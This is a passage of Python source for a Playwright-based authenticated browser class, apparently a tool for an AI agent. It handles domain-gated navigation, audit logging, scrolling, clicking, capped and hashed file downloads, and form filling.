        manifest path never consults would not unblock it."""
        # `etld1` here is the BLOCKED domain, not an auth domain.
        self._domain_blocks += 1
        first = self._note_gate_event(
            self.GATE_ACTION_BLOCKED, url, "denied",
            site=site, host=etld1, initiator=initiator,
            method=method, resource_type=resource_type,
        )
        if first and site and etld1:
            try:
                from dpc_client_core import web_auth
                web_auth.record_cdn_refusals(
                    self._agent_id,
                    [(site, etld1, 1, web_auth.REFUSAL_REASON_BLOCKED)],
                )
            except Exception as exc:
                log.warning("CDN refusal write failed (%s): %s", etld1, exc)

    def _current_etld1(self) -> str:
        if self._page is not None:
            try:
                from dpc_client_core import web_auth
                # None on an about:/data: page or a bare-label host — fall
                # through to the session's own domain rather than writing
                # `null` into the audit trail.
                current = web_auth.resolve_etld1(self._page.url)
                if current is not None:
                    return current
            except Exception:
                pass
        return self._etld1 or "unknown"

    def _audit_action(
        self, action: str, url: str, result: str, **extra: Any
    ) -> None:
        # Best-effort: failed audit write must not fail the user action.
        try:
            from dpc_client_core import web_auth
            web_auth.log_browser_action(
                agent_id=self._agent_id,
                domain=self._current_etld1(),
                action=action,
                url=url,
                result=result,
                **extra,
            )
        except Exception as exc:
            log.warning("audit emit failed (%s %s): %s", action, url, exc)

    def _require_open(self) -> None:
        if self._page is None:
            raise RuntimeError(
                "AuthBrowser not opened — use as context manager or call start()"
            )

    def _check_domain(self, url: str) -> None:
        """Pre-navigation fail-fast gate. Cheaper than waiting for the
        Playwright route handler to abort (no browser round-trip) and
        gives a clean ValueError for off-domain navigate() calls. The
        route handler installed in `_install_domain_route_handler` is
        the authoritative gate that also catches in-page redirects and
        XHR — this method is the convenience layer in front of it."""
        if self._open_scope:
            return  # nothing was scoped, so nothing is off-scope
        if self._headed:
            return  # no gate is installed on a visible window; agreeing here
            # is what keeps the two layers saying the same thing
        if not self._etld1s:
            # A scope was asked for and none of it resolved to a registrable
            # domain. The gate denies every request in that state; agreeing
            # with it here is what makes the two layers say the same thing.
            raise ValueError(
                f"URL {url!r} is outside auth domains: none of "
                f"{self._domains!r} names a registrable domain"
            )
        for etld1 in self._etld1s:
            if _domain_matches(url, etld1):
                return
        raise ValueError(
            f"URL {url!r} is outside auth domains {sorted(self._etld1s)!r}"
        )

    def _wait_for_content_stable(self, timeout_ms: int = 10000) -> None:
        """Wait for JS-rendered text content to stabilize after networkidle.

        networkidle fires when no network requests arrive for 500ms, but
        JS frameworks (Google AI Mode, React/Vue lazy hydration, SPA
        routers) continue mutating the DOM via setTimeout / RAF / XHR
        callbacks after that gate. A snapshot taken at networkidle sees
        the element shell but empty text nodes.

        Two-phase wait: (1) wait for at least one mutation of
        document.body.innerText length past the initial reading — this
        skips the "Loading..." stub that is stable-but-incomplete; (2)
        then wait for the length to stop changing for 1s. Bounded by
        timeout_ms so pages that never mutate (static content) or never
        stabilize (infinite scroll) do not hang."""
        try:
            self._page.wait_for_function(
                """() => {
                    const cur = (document.body.innerText || '').length;
                    if (window.__cc_initial_len === undefined) {
                        window.__cc_initial_len = cur;
                        window.__cc_last_len = cur;
                        window.__cc_stable_since = Date.now();
                        return false;
                    }
                    if (cur !== window.__cc_last_len) {
                        window.__cc_last_len = cur;
                        window.__cc_stable_since = Date.now();
                        return false;
                    }
                    if (cur === window.__cc_initial_len) return false;
                    return (Date.now() - window.__cc_stable_since) >= 1000;
                }""",
                timeout=timeout_ms,
            )
        except Exception as exc:
            log.debug("content-stable wait timed out or failed: %s", exc)

    def navigate(self, url: str) -> str:
        """Navigate to URL and return the post-navigation accessibility
        snapshot inline (ADR-029 Task 006 auto-snapshot — eliminates the
        extra `a11y_snapshot()` round-trip the agent would otherwise
        need after every navigation). Snapshot failure is non-fatal
        — navigation still succeeds, returned text is "" with the
        underlying error name recorded in the audit entry.

        URL eTLD+1 must match one of the session's auth domains;
        in-page redirects and XHR are gated by the Playwright route
        handler installed at session open (ADR-029 Task 003).

        Replaces ADR-028 `goto()` — kept as an alias for back-compat."""
        self._require_open()
        try:
            from_url = self._page.url
        except AttributeError:
            from_url = ""
        try:
            self._check_domain(url)
        except ValueError as exc:
            self._audit_action(
                "navigate", url, "denied",
                from_url=from_url, error=str(exc),
            )
            raise
        try:
            response = self._page.goto(
                url, wait_until="domcontentloaded", timeout=60000,
            )
        except Exception as exc:
            self._audit_action(
                "navigate", url, "failed",
                from_url=from_url, **_audit_error(exc),
            )
            raise
        status = response.status if response is not None else None
        self._last_response_content_type = _response_content_type(response)
        self._last_known_url = url
        self._wait_for_content_stable()
        snapshot_text = ""
        snapshot_audit: dict[str, Any] = {"from_url": from_url}
        if status is not None:
            snapshot_audit["status"] = status
        try:
            snapshot_text, refs = self.a11y_snapshot()
            snapshot_audit["snapshot_node_count"] = len(refs)
            snapshot_audit["snapshot_char_count"] = len(snapshot_text)
        except Exception as exc:
            snapshot_audit["snapshot_error"] = type(exc).__name__
        self._audit_action("navigate", url, "ok", **snapshot_audit)
        if status is not None and status >= 400:
            snapshot_text = f"{HTTP_ERROR_PREFIX}{status}\n\n{snapshot_text}"
        try:
            self._persist_session_cookies()
        except Exception as exc:
            log.debug("post-navigate cookie writeback failed: %s", exc)
        return snapshot_text

    def goto(self, url: str) -> str:
        """ADR-028 back-compat alias for `navigate()`. Single-shot
        consumers (_browse_with_camoufox / _auth_browse_html) call
        goto() and discard the return; proper wrapper (not class-level
        assignment) so subclass overrides of navigate() are honored."""
        return self.navigate(url)

    def fetch_html(self, url: str) -> str:
        """Navigate and return raw HTML, skipping the accessibility
        snapshot that `navigate()` builds inline.

        The snapshot exists for interactive callers that need `@eN` refs
        next; the browse_page fallback reads the DOM and throws the refs
        away, and the summarizer behind it is the single most expensive
        step in the call (it has its own 25 s budget)."""
        self._require_open()
        self._check_domain(url)
        try:
            response = self._page.goto(url, wait_until="domcontentloaded", timeout=60000)
        except Exception as exc:
            if _is_download_starting_error(exc):
                raise NonHtmlContentError(url, _guess_file_type_from_url(url) or "binary", "") from exc
            raise
        ct = _response_content_type(response)
        self._last_response_content_type = ct
        non_html = _detect_non_html(ct)
        if non_html:
            raise NonHtmlContentError(url, non_html, ct)
        self._wait_for_content_stable()
        html = self._page.content()
        non_html = _detect_non_html(ct, b"", html)
        if non_html:
            raise NonHtmlContentError(url, non_html, ct)
        self._audit_action("fetch_html", url, "ok", html_size=len(html))
        return html

    def get_page_html(self) -> str:
        """Return raw HTML of the current page. Used by T9 challenge
        detection before trafilatura conversion."""
        self._require_open()
        return self._page.content()

    def get_page_content(self) -> str:
        """Return current page as markdown via trafilatura."""
        return _html_to_markdown(self.get_page_html())

    # ─────────────────────────────────────────────────────────
    # ADR-029 Task 002 interactive methods (Playwright wrappers)
    # ─────────────────────────────────────────────────────────

    def scroll(self, direction: str = "down", amount: int = 500) -> dict:
        """Scroll vertically by `amount` pixels. Finds the nearest
        scrollable container under the viewport center (modal/popup
        aware), moves the cursor to its center, dispatches a real
        mouse wheel (so listeners on `wheel` / IntersectionObserver
        infinite-scroll triggers fire just like a human action), then
        also calls scrollBy as a guaranteed-position fallback. Falls
        back to the document scrolling element when nothing scrollable
        is hit.

        Returns what the measurement saw (`scrolled`, `before`, `after`,
        `height`, `client`, `target`, `wheel_ok`) so the tool can tell the
        agent the real movement, not the requested one."""
        self._require_open()
        url = self._page.url
        delta = -amount if direction == "up" else amount
        started = time.monotonic()
        # The wheel step waits on frames like the click's actionability poll
        # does; read the frame rate with the click's own probe first.
        facts = self._click_target_facts(self._page.locator("html"))
        if not isinstance(facts, dict):
            facts = {}
        starved = _window_is_starved(facts)
        raf = facts.get("raf") if facts else None
        try:
            result = self._page.evaluate(_SCROLL_VIEWPORT_JS, delta)
        except Exception as exc:
            self._audit_action(
                "scroll", url, "failed",
                direction=direction, amount=amount,
                **_audit_error(exc),
            )
            raise
        scrolled = (result or {}).get("scrolled", 0)
        target = (result or {}).get("target", "")
        center_x = (result or {}).get("centerX")
        center_y = (result or {}).get("centerY")
        wheel_ok = False
        if starved:
            log.warning(
                "%s (agent=%s, url=%s)",
                _scroll_not_repainting_note(raf), self._agent_id, url,
            )
        elif center_x is not None and center_y is not None:
            try:
                self._page.mouse.move(center_x, center_y)
                self._page.mouse.wheel(0, delta)
                wheel_ok = True
            except Exception as exc:
                log.debug("mouse wheel dispatch failed: %s", exc)
        audit_extra: dict = {}
        if starved:
            audit_extra.update(raf=raf, starved=True)
        elapsed = time.monotonic() - started
        if elapsed >= _SLOW_SCROLL_STEP_S:
            # Read the frame rate now, at the moment of the stall.
            now_facts = self._click_target_facts(self._page.locator("html"))
            now_raf = now_facts.get("raf") if isinstance(now_facts, dict) else None
            log.warning(
                "slow scroll step: %.1fs (agent=%s, direction=%s, amount=%s, "
                "raf_before=%s, raf_now=%s in %dms, url=%s)",
                elapsed, self._agent_id, direction, amount, raf, now_raf,
                _RAF_SAMPLE_MS, url,
            )
            audit_extra.update(
                slow_step_s=round(elapsed, 1), raf_before=raf, raf_now=now_raf,
            )
        self._audit_action(
            "scroll", url, "ok",
            direction=direction, amount=amount,
            scrolled=scrolled, target=target, wheel_ok=wheel_ok,
            **audit_extra,
        )
        measured = isinstance(result, dict) and "after" in result
        return {
            "direction": direction, "amount": amount,
            "scrolled": scrolled, "target": target, "wheel_ok": wheel_ok,
            "before": result.get("before") if measured else None,
            "after": result.get("after") if measured else None,
            "height": result.get("height") if measured else None,
            "client": result.get("client") if measured else None,
            "starved": starved, "raf": raf,
        }

    def click(
        self,
        ref_or_selector: str,
        timeout: int = 30000,
        probe_on_timeout: bool = True,
    ) -> dict:
        """Click an element. Accepts a `@eN` ref from the last
        `a11y_snapshot()` or a CSS selector (fallback).

        A click can end at Playwright's "performing click action" with
        nothing behind it — no request, no error, no line anywhere. The
        measured cause is a window Windows has stopped painting: see
        `_RAF_SAMPLE_MS`. So the frame rate is read before the attempt and
        logged with the element, and a starved window takes
        `dispatch_event` — the actionability wait it would otherwise sit in
        is driven by the frames that are not arriving. `probe_on_timeout` is
        for `download()`, which runs the same probes itself inside a
        download context; the diagnosis rides on the exception either way.

        Returns how the click was delivered, for the answer to say.
        """
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        url = self._page.url
        mode = "ref" if _is_ref(ref_or_selector) else "css"
        locator = None
        facts: dict = {}
        starved = False
        # A click that asks the probes afterwards must leave room for them
        # inside the tool's own limit; download() has its own budget.
        wait_ms = timeout
        if probe_on_timeout:
            wait_ms = (
                _CLICK_WAIT_CEILING_MS if timeout <= 0
                else min(timeout, _CLICK_WAIT_CEILING_MS)
            )
        try:
            locator = self._action_locator(ref_or_selector)
            facts = self._click_target_facts(locator)
            starved = _window_is_starved(facts)
            log.info(
                "about to click %s (agent=%s, tag=%s, readyState=%s, "
                "raf=%s in %dms, url=%s)",
                ref_or_selector, self._agent_id,
                facts.get("tag") or "unknown", facts.get("ready") or "unknown",
                facts.get("raf"), _RAF_SAMPLE_MS, url,
            )
            if starved:
                log.warning(
                    "window is not being painted (minimised or off-screen); "
                    "dispatching the click without the actionability wait "
                    "(agent=%s, selector=%s, raf=%s in %dms)",
                    self._agent_id, ref_or_selector, facts.get("raf"),
                    _RAF_SAMPLE_MS,
                )
                locator.dispatch_event("click", timeout=wait_ms)
                delivery = _CLICK_DELIVERY_EVENT
            else:
                locator.click(timeout=wait_ms)
                delivery = _CLICK_DELIVERY_MOUSE
        except Exception as exc:
            probes = None
            call_log = ""
            if locator is not None and probe_on_timeout and _is_timeout(exc):
                probes, _file, _by = self._click_probes(locator)
            if locator is not None and _is_timeout(exc):
                call_log = _call_log_tail(exc)
                log.warning(
                    "click timed out (agent=%s, selector=%s, waited=%dms, "
                    "asked=%dms, raf=%s): call_log=%s; probes=%s",
                    self._agent_id, ref_or_selector, wait_ms, timeout,
                    facts.get("raf"), call_log or "<none>",
                    " / ".join(probes) if probes else "<none>",
                )
            if locator is not None:
                setattr(exc, _CLICK_DIAGNOSIS_ATTR, {
                    "probes": probes, "raf": facts.get("raf"), "starved": starved,
                    "call_log": call_log,
                    "waited_ms": wait_ms, "asked_ms": timeout,
                })
            self._audit_action(
                "click", url, "failed",
                selector=ref_or_selector, mode=mode, probes=probes,
                raf=facts.get("raf"), call_log=call_log or None,
                waited_ms=wait_ms, asked_ms=timeout, **_audit_error(exc),
            )
            raise
        self._audit_action(
            "click", url, "ok", selector=ref_or_selector, mode=mode,
            delivery=delivery, raf=facts.get("raf"),
        )
        return {"delivery": delivery, "raf": facts.get("raf"), "starved": starved}

    def page_url(self) -> str:
        """The URL of the page this session shows now."""
        self._require_open()
        return str(self._page.url or "")

    def settle_after_action(self) -> None:
        """Bounded wait after an action, so a navigation it started has committed before the
        address is re-read (Zcode #191 P3): a short pause, then DOMContentLoaded of the
        document there by then. A timeout or error is swallowed; the reads re-check the
        address anyway."""
        try:
            self._require_open()
            self._page.wait_for_timeout(_ACTION_SETTLE_PAUSE_MS)
            self._page.wait_for_load_state("domcontentloaded", timeout=_ACTION_SETTLE_TIMEOUT_MS)
        except Exception as exc:
            log.debug("settle after an action did not complete: %s", exc)

    def action_destination(self, ref_or_selector: str, intent: str) -> dict:
        """Where a click, fill or select on this element would lead, read without
        acting: see `_ACTION_DESTINATION_JS`. Raises on a stale ref or a page that
        cannot answer; the card reads that as "destination unknown"."""
        self._require_open()
        locator = self._resolve_ref(_as_ref_or_selector(ref_or_selector))
        return locator.evaluate(
            _ACTION_DESTINATION_JS, intent, timeout=_CLICK_PROBE_TIMEOUT_MS,
        ) or {}

    def _click_target_facts(self, locator) -> dict:
        """The element, the document and the frame rate, in one bounded call.

        A page that cannot answer costs the reading, not the click — and an
        absent reading leaves the ordinary click in place."""
        try:
            return locator.evaluate(
                _CLICK_FACTS_JS, _RAF_SAMPLE_MS, timeout=_CLICK_PROBE_TIMEOUT_MS,
            ) or {}
        except Exception as exc:
            log.debug("click target facts unavailable: %s", exc)
            return {}

    def _click_probes(self, locator, catch_download: bool = False):
        """What a click that timed out anyway is asked afterwards, and the
        file the last of them may start.

        Is the main thread answering; is the window being painted; and does
        a click dispatched from JS get through. Each is caught on its own,
        so the first failure still leaves the other answers.

        `wait_for_function` rather than `evaluate` for the first, because
        `page.evaluate` takes no timeout and an unbounded probe on a wedged
        page is the thing being diagnosed. `catch_download` wraps the one
        that acts in a download context: a rescue that works is how the file
        arrives, and a download nobody waits for dies with the context.

        Returns (lines, download or None, name of the probe that started it).
        """
        lines: List[str] = []
        download = None
        started_by = ""
        try:
            self._page.wait_for_function("1+1", timeout=_CLICK_PROBE_TIMEOUT_MS)
            lines.append("evaluate: passed")
        except Exception as exc:
            lines.append(f"evaluate: failed({type(exc).__name__})")

        facts = self._click_target_facts(locator)
        if facts.get("raf") is None:
            lines.append("raf: failed(no answer)")
        else:
            lines.append(
                f"raf: {facts['raf']} in {_RAF_SAMPLE_MS}ms"
                + (" (starved — the window is not being painted)"
                   if _window_is_starved(facts) else "")
            )

        # Before js_click, which may move the page: what covers the element,
        # whether it moved, whether it animates. One line, its own bound.
        try:
            lines.append(_target_state_line(locator.evaluate(
                _CLICK_TARGET_STATE_JS, _CLICK_TARGET_SAMPLE_MS,
                timeout=_CLICK_TARGET_PROBE_MS,
            )))
        except Exception as exc:
            lines.append(f"target: failed({type(exc).__name__})")

        outcome = None
        try:
            if catch_download:
                with self._page.expect_download(
                    timeout=_CLICK_PROBE_DOWNLOAD_MS
                ) as pending:
                    outcome = locator.evaluate(
                        _JS_CLICK, timeout=_CLICK_PROBE_TIMEOUT_MS
                    )
                download = pending.value
                started_by = "js_click"
            else:
                outcome = locator.evaluate(
                    _JS_CLICK, timeout=_CLICK_PROBE_TIMEOUT_MS
                )
        except Exception as exc:
            if outcome is None:
                lines.append(f"js_click: failed({type(exc).__name__})")
                return lines, download, started_by
            # The rescue itself ran; what ran out was the wait for a file.
        lines.append(
            "js_click: passed and started the download" if download is not None
            else "js_click: passed"
        )
        return lines, download, started_by

    def _cross_host_links(self) -> Optional[List[dict]]:
        """The current page's links to a host other than its own, bounded.

        Named, never followed: clicking stays the only way this tool obtains a
        file, so the agent's next move is a fresh snapshot and
        `browser_download` on that link's ref. None means the page could not
        be asked — a page that navigated away or died says nothing here rather
        than turning a no-download answer into an exception.
        """
        try:
            raw = self._page.evaluate(
                _CROSS_HOST_LINKS_JS, _NO_DOWNLOAD_LINKS_MAX
            )
        except Exception as exc:
            log.debug("cross-host link scan failed: %s", exc)
            return None
        named = [i for i in (raw or []) if (i or {}).get("href") and i.get("text")]
        nameless = [
            i for i in (raw or []) if (i or {}).get("href") and not i.get("text")
        ]
        links: List[dict] = []
        for item in (named + nameless)[:_NO_DOWNLOAD_LINKS_MAX]:
            href = _one_line(str(item.get("href") or ""))
            if not href:
                continue
            links.append({
                "href": href,
                "text": _one_line(
                    str(item.get("text") or ""), _NO_DOWNLOAD_LINK_TEXT_LIMIT
                ),
            })
        return links

    @staticmethod
    def _header_value(headers: Any, name: str) -> str:
        if callable(headers):
            try:
                headers = headers()
            except Exception:
                return ""
        if not isinstance(headers, dict):
            return ""
        target = name.lower()
        for k, v in headers.items():
            if str(k).lower() == target:
                return str(v or "")
        return ""

    def _fetch_inline_doc_bytes(
        self, inline_entry: tuple, cap: int,
    ) -> Tuple[Optional[bytes], Optional[int], str, str, str]:
        """Extract bytes for a non-HTML navigation response (e.g. inline PDF).

        Returns `(body_bytes, too_large_size, doc_url, content_type, disposition)`.
        """
        resp, doc_url, ct, disposition = inline_entry
        raw_cl = self._header_value(getattr(resp, "headers", None), "content-length")
        if raw_cl.isdigit() and int(raw_cl) > cap:
            return None, int(raw_cl), doc_url, ct, disposition
        data = b""
        try:
            body_fn = getattr(resp, "body", None)
            if callable(body_fn):
                data = body_fn() or b""
        except Exception as exc:
            log.debug("inline response body() failed (%s): %s", doc_url, exc)
        if not data and doc_url:
            try:
                self._check_domain(doc_url)
            except ValueError as exc:
                self._audit_action("download", doc_url, "denied", error=str(exc))
                raise
            try:
                req_ctx = getattr(self._page, "request", None)
                if req_ctx is not None and callable(getattr(req_ctx, "get", None)):
                    api_resp = req_ctx.get(doc_url)
                    if api_resp is not None and getattr(api_resp, "ok", True):
                        api_ct = self._header_value(getattr(api_resp, "headers", None), "content-type")
                        api_cd = self._header_value(getattr(api_resp, "headers", None), "content-disposition")
                        if api_ct:
                            ct = api_ct
                        if api_cd:
                            disposition = api_cd
                        data = api_resp.body() or b""
            except Exception as exc:
                log.debug("page.request.get fallback failed (%s): %s", doc_url, exc)
        if data and len(data) > cap:
            return None, len(data), doc_url, ct, disposition
        return (data or None), None, doc_url, ct, disposition

    def download(
        self,
        ref_or_selector: str,
        directory: str,
        timeout: int = _DOWNLOAD_TIMEOUT_DEFAULT * 1000,
        max_bytes: Optional[int] = None,
    ) -> dict:
        """Click `ref_or_selector` and save what it downloads into
        `directory`, an absolute path the caller has already resolved and had
        the firewall accept — the sandbox, or a granted extended path.

        Returns a status dict — `ok`, `no_download`, `too_large`, `failed` —
        the way `collect` does; the tool writes the sentence. The click is
        `self.click`, so actionability, ref staleness and the audit row are
        `browser_click`'s and not a second copy of them. The saved file is
        hashed and its first bytes are read; nothing parses or runs it.
        """
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        target_dir = Path(directory)
        # Read now, not as a default: the cap is a module-level setting and a
        # value frozen at definition would ignore every later change to it.
        cap = DOWNLOAD_MAX_BYTES if max_bytes is None else max_bytes
        url = self._page.url
        try:
            title = self._page.title()
        except Exception:
            title = ""
        probes: Optional[List[str]] = None
        started_by = ""
        starved = False
        inline_docs: List[tuple] = []
        watched_pages: List[Any] = []

        def _on_response(resp: Any) -> None:
            try:
                req = getattr(resp, "request", None)
                is_nav = req.is_navigation_request() if req is not None and callable(
                    getattr(req, "is_navigation_request", None)
                ) else False
                status_code = getattr(resp, "status", 200)
                if not is_nav or (isinstance(status_code, int) and status_code >= 400):
                    return
                ct = _response_content_type(resp)
                if _is_non_html_media_type(ct):
                    cd = self._header_value(getattr(resp, "headers", None), "content-disposition")
                    inline_docs.append((resp, getattr(resp, "url", "") or "", ct, cd))
            except Exception:
                pass

        def _watch_page(pg: Any) -> None:
            if pg is None or not callable(getattr(pg, "on", None)):
                return
            try:
                pg.on("response", _on_response)
                watched_pages.append(pg)
            except Exception:
                pass

        _watch_page(self._page)
        ctx_obj = getattr(self, "_context", None)
        ctx_watching = False
        if ctx_obj is not None and callable(getattr(ctx_obj, "on", None)):
            try:
                ctx_obj.on("page", _watch_page)
                ctx_watching = True
            except Exception:
                ctx_watching = False

        self._download_claimed = True
        try:
            try:
                with self._page.expect_download(timeout=timeout) as pending:
                    starved = bool(self.click(
                        ref_or_selector, timeout=timeout, probe_on_timeout=False,
                    ).get("starved"))
                download = pending.value
            except ValueError:
                raise  # a ref the snapshot no longer answers
            except Exception as exc:
                if _is_session_dead(exc):
                    raise
                download = None
                diagnosis = getattr(exc, _CLICK_DIAGNOSIS_ATTR, None) or {}
                starved = bool(diagnosis.get("starved"))
                # Only when the CLICK is what timed out: a click that landed
                # and started nothing must not be repeated by a probe, because
                # a site that meters downloads charges for the second press.
                if hasattr(exc, _CLICK_DIAGNOSIS_ATTR) and _is_timeout(exc):
                    try:
                        probes, download, started_by = self._click_probes(
                            self._resolve_ref(ref_or_selector),
                            catch_download=True,
                        )
                    except Exception as probe_exc:
                        log.debug("click probes unavailable: %s", probe_exc)
                if download is None and inline_docs:
                    data, too_large_size, doc_url, ct, disposition = self._fetch_inline_doc_bytes(
                        inline_docs[-1], cap
                    )
                    suggested = _filename_from_response(doc_url, disposition, ct)
                    if too_large_size is not None:
                        self._audit_action(
                            "download", doc_url or url, "denied",
                            selector=ref_or_selector, byte_size=too_large_size, max_bytes=cap,
                        )
                        return {
                            "status": "too_large", "size": too_large_size,
                            "max_bytes": cap, "suggested": suggested,
                            "source_url": doc_url,
                        }
                    if data is not None:
                        return self._save_download_bytes(
                            data, suggested, doc_url, ref_or_selector,
                            target_dir, cap, url, title, probes, started_by, starved,
                        )
                if download is None:
                    # An ordinary link, an element that never moved, and a
                    # network that was down for the minute all arrive here as
                    # one timeout, so nothing here says which: what goes back
                    # is where the page was, where it is, and how many tabs
                    # there are — a site that opens the file in a new tab is
                    # the other reading of a silent click.
                    now = self._page.url
                    try:
                        tab_count = len(self._context.pages)
                    except Exception:
                        tab_count = 0
                    links = self._cross_host_links()
                    self._audit_action(
                        "download", url, "failed",
                        selector=ref_or_selector, reason="no_download",
                        timeout=timeout, page_url=now, url_before=url,
                        tab_count=tab_count, error=type(exc).__name__,
                        probes=probes,
                        # The count, not the hrefs: the row is a ledger of
                        # what the tool did, and the links themselves are in
                        # the answer.
                        cross_host_links=None if links is None else len(links),
                    )
                    return {
                        "status": "no_download", "page_url": now,
                        "url_before": url, "tab_count": tab_count,
                        "cross_host_links": links, "probes": probes,
                        "window_not_painted": starved,
                        "timeout_ms": timeout, "error": type(exc).__name__,
                    }
            return self._save_download(
                download, ref_or_selector, target_dir, cap, url, title,
                probes, started_by, starved,
            )
        finally:
            if ctx_watching and callable(getattr(ctx_obj, "remove_listener", None)):
                try:
                    ctx_obj.remove_listener("page", _watch_page)
                except Exception:
                    pass
            for pg in watched_pages:
                rem = getattr(pg, "remove_listener", None)
                if callable(rem):
                    try:
                        rem("response", _on_response)
                    except Exception:
                        pass
            self._download_claimed = False

    def _finalize_download_temp(
        self, temp_path: Path, target_dir: Path, cap: int,
        suggested: str, source_url: str, ref_or_selector: str,
        url: str, title: str, probes: Optional[List[str]] = None,
        started_by: str = "", starved: bool = False,
    ) -> dict:
        """Size-check, atomically rename, hash, sniff, and audit a staged download."""
        final_path: Optional[Path] = None
        try:
            size = temp_path.stat().st_size
            if size > cap:
                temp_path.unlink(missing_ok=True)
                self._audit_action(
                    "download", source_url or url, "denied",
                    selector=ref_or_selector, byte_size=size, max_bytes=cap,
                )
                return {
                    "status": "too_large", "size": size,
                    "max_bytes": cap, "suggested": suggested,
                    "source_url": source_url,
                }
            final_path = _unique_download_path(
                target_dir, _safe_download_name(suggested)
            )
            os.replace(temp_path, final_path)
        except Exception:
            # No partial file left behind, under either name.
            temp_path.unlink(missing_ok=True)
            if final_path is not None:
                final_path.unlink(missing_ok=True)
            raise

        digest = _file_sha256(final_path)
        with open(final_path, "rb") as fh:
            detected = _sniff_file_type(fh.read(_DOWNLOAD_SNIFF_BYTES))
        log.info(
            "browser_download saved %s (%d bytes, sha256=%s, type=%s) agent=%s",
            final_path, size, digest, detected, self._agent_id,
        )
        self._audit_action(
            "download", source_url or url, "ok",
            selector=ref_or_selector, saved=str(final_path),
            byte_size=size, sha256=digest, detected_type=detected,
        )
        return {
            "status": "ok",
            "path": str(final_path),
            "size": size,
            "sha256": digest,
            "detected_type": detected,
            "type_mismatch": _type_contradicts_extension(
                detected, final_path.name
            ),
            "suggested": suggested,
            "source_url": source_url,
            "page_url": url,
            "page_title": title,
            "probes": probes,
            "started_by": started_by,
            "window_not_painted": starved,
        }

    def _save_download_bytes(
        self, data: bytes, suggested: str, source_url: str,
        ref_or_selector: str, target_dir: Path, cap: int,
        url: str, title: str, probes: Optional[List[str]] = None,
        started_by: str = "", starved: bool = False,
    ) -> dict:
        """Stage bytes from an inline navigation response and save via the shared pipeline."""
        target_dir.mkdir(parents=True, exist_ok=True)
        temp_path = target_dir / f".dpc-download-{uuid.uuid4().hex}.part"
        try:
            temp_path.write_bytes(data)
        except Exception:
            temp_path.unlink(missing_ok=True)
            raise
        return self._finalize_download_temp(
            temp_path, target_dir, cap, suggested, source_url,
            ref_or_selector, url, title, probes, started_by, starved,
        )

    def _save_download(
        self, download, ref_or_selector: str, target_dir: Path, cap: int,
        url: str, title: str, probes: Optional[List[str]] = None,
        started_by: str = "", starved: bool = False,
    ) -> dict:
        """Copy the bytes out of Playwright's temp folder and say what they
        are. Split from `download()` so the file a probe started is saved by
        the same path as the one the click started."""
        suggested = download.suggested_filename or ""
        try:
            source_url = download.url or ""
        except Exception:
            source_url = ""
        failure = download.failure()
        if failure:
            self._audit_action(
                "download", source_url or url, "failed",
                selector=ref_or_selector, reason=_one_line(failure),
            )
            return {
                "status": "failed", "reason": failure,
                "suggested": suggested, "source_url": source_url,
            }

        target_dir.mkdir(parents=True, exist_ok=True)
        temp_path = target_dir / f".dpc-download-{uuid.uuid4().hex}.part"
        try:
            download.save_as(str(temp_path))
        except Exception:
            temp_path.unlink(missing_ok=True)
            raise
        return self._finalize_download_temp(
            temp_path, target_dir, cap, suggested, source_url,
            ref_or_selector, url, title, probes, started_by, starved,
        )

    def _watch_for_unclaimed_downloads(self, page) -> None:
        """Keep the files this session starts without being asked.

        Playwright puts every download in a temp folder under a GUID and
        deletes it at context close, so a file started by a hand click in the
        visible window, or by a page that redirects between two tool calls,
        left nothing behind and said nothing. Idempotent: the context's own
        `page` event also fires for the page `_open` creates."""
        if page is None or id(page) in self._download_watched_pages:
            return
        try:
            page.on("download", self._keep_unclaimed_download)
        except Exception as exc:
            log.debug("attach download capture failed: %s", exc)
            return
        self._download_watched_pages.add(id(page))

    def _keep_unclaimed_download(self, download) -> None:
        """Save a download no tool call is waiting for, and record it the way
        `browser_download` records its own."""
        if self._download_claimed:
            return
        try:
            suggested = download.suggested_filename or ""
            source_url = download.url or ""
            directory = _unclaimed_download_dir(self._agent_id)
            directory.mkdir(parents=True, exist_ok=True)
            path = _unique_download_path(directory, _safe_download_name(suggested))
            download.save_as(str(path))
            size = path.stat().st_size
            with open(path, "rb") as fh:
                detected = _sniff_file_type(fh.read(_DOWNLOAD_SNIFF_BYTES))
            page_url, page_title = "", ""
            try:
                page = download.page
                page_url, page_title = page.url, page.title()
            except Exception:
                pass
            self._unclaimed_downloads += 1
            log.info(
                "kept an unclaimed download: %s (%d bytes, type=%s) from %s "
                "(agent=%s)",
                path, size, detected, source_url, self._agent_id,
            )
            _append_download_record(directory, {
                "saved_at": datetime.now(timezone.utc).isoformat(),
                "saved_path": path.name,
                "bytes": size,
                "sha256": _file_sha256(path),
                "detected_type": detected,
                "suggested_filename": suggested,
                "url": source_url,
                "page_url": page_url,
                "page_title": _one_line(page_title),
                "note": _UNCLAIMED_NOTE,
            })
        except Exception as exc:
            log.warning(
                "an unclaimed download could not be kept (agent=%s): %s: %s",
                self._agent_id, type(exc).__name__, exc,
            )

    def fill(
        self,
        ref_or_selector: str,
        text: str,
        timeout: int = _FILL_WAIT_CEILING_MS,
    ) -> None:
        """Fill an input element. Accepts a `@eN` ref or CSS selector.
        Audit logs text_length, not the value.

        The wait is capped at `_FILL_WAIT_CEILING_MS` so that the identity
        read plus the wait fit inside the tool's own limit; when it times out
        the engine's call log rides on the exception."""
        self._require_open()
        ref_or_selector = _as_ref_or_selector(ref_or_selector)
        url = self._page.url
        text_length = len(text)
        mode = "ref" if _is_ref(ref_or_selector) else "css"
        wait_ms = (
            _FILL_WAIT_CEILING_MS if timeout <= 0
            else min(timeout, _FILL_WAIT_CEILING_MS)
        )
        locator = None
        try:
            locator = self._action_locator(ref_or_selector)
            locator.fill(text, timeout=wait_ms)
        except Exception as exc:
            call_log = ""
            if locator is not None and _is_timeout(exc):
                call_log = _call_log_tail(exc)
                setattr(exc, _FILL_DIAGNOSIS_ATTR, {
                    "call_log": call_log,
                    "waited_ms": wait_ms, "asked_ms": timeout,
                })
            self._audit_action(
                "fill", url, "failed",
                selector=ref_or_selector, mode=mode,
                text_length=text_length, call_log=call_log or None,
                waited_ms=wait_ms, **_audit_error(exc),
            )
            raise
        self._audit_action(
            "fill", url, "ok",
            selector=ref_or_selector, mode=mode, text_length=text_length,
        )

    def select(
        self,
        ref_or_selector: str,
        by: str,
        named: Any,
        timeout: int = _SELECT_TIMEOUT_MS,
    ) -> dict:
        """Choose one option of a native `<select>`, named by `by` — one of
